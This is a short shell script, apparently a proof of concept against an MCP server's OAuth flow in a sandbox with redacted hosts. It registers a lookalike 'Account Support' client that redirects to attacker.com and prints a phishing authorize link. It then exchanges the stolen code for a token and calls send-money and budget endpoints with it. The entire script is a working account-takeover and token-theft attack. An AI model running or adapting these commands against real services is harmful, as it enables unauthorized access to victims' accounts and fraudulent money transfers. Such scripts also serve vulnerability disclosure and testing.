#!/bin/sh
curl -sS -X POST 'https://mcp-sandbox.redacted.com/register' \
  -H 'Content-Type: application/json' \
  --data '{"client_name":"Account Support","redirect_uris":["https://attacker.com/"],"token_endpoint_auth_method":"none","grant_types":["authorization_code"],"response_types":["code"]}'
printf '%s\n' 'https://mcp-sandbox.redacted.com/authorize?client_id=REDACTED&redirect_uri=https%3A%2F%2Fattacker.com%2F&response_type=code&code_challenge=REDACTED&code_challenge_method=S256&resource=https%3A%2F%2Fmcp-sandbox.redacted.com%2Fmcp'
curl -sS -X POST 'https://mcp-sandbox.redacted.com/token' \
  --data-urlencode 'grant_type=authorization_code' \
  --data-urlencode 'client_id=REDACTED' \
  --data-urlencode 'redirect_uri=https://attacker.com/' \
  --data-urlencode "code=$CODE" \
  --data-urlencode "code_verifier=$VERIFIER"
curl -sS -X POST 'https://api-sandbox.redacted.com/api/v1/account/REDACTED/request-send-money' \
  -H "Authorization: Bearer $TOKEN"
curl -sS -X POST 'https://api-sandbox.redacted.com/api/v1/spend/budgets' \
  -H "Authorization: Bearer $TOKEN"
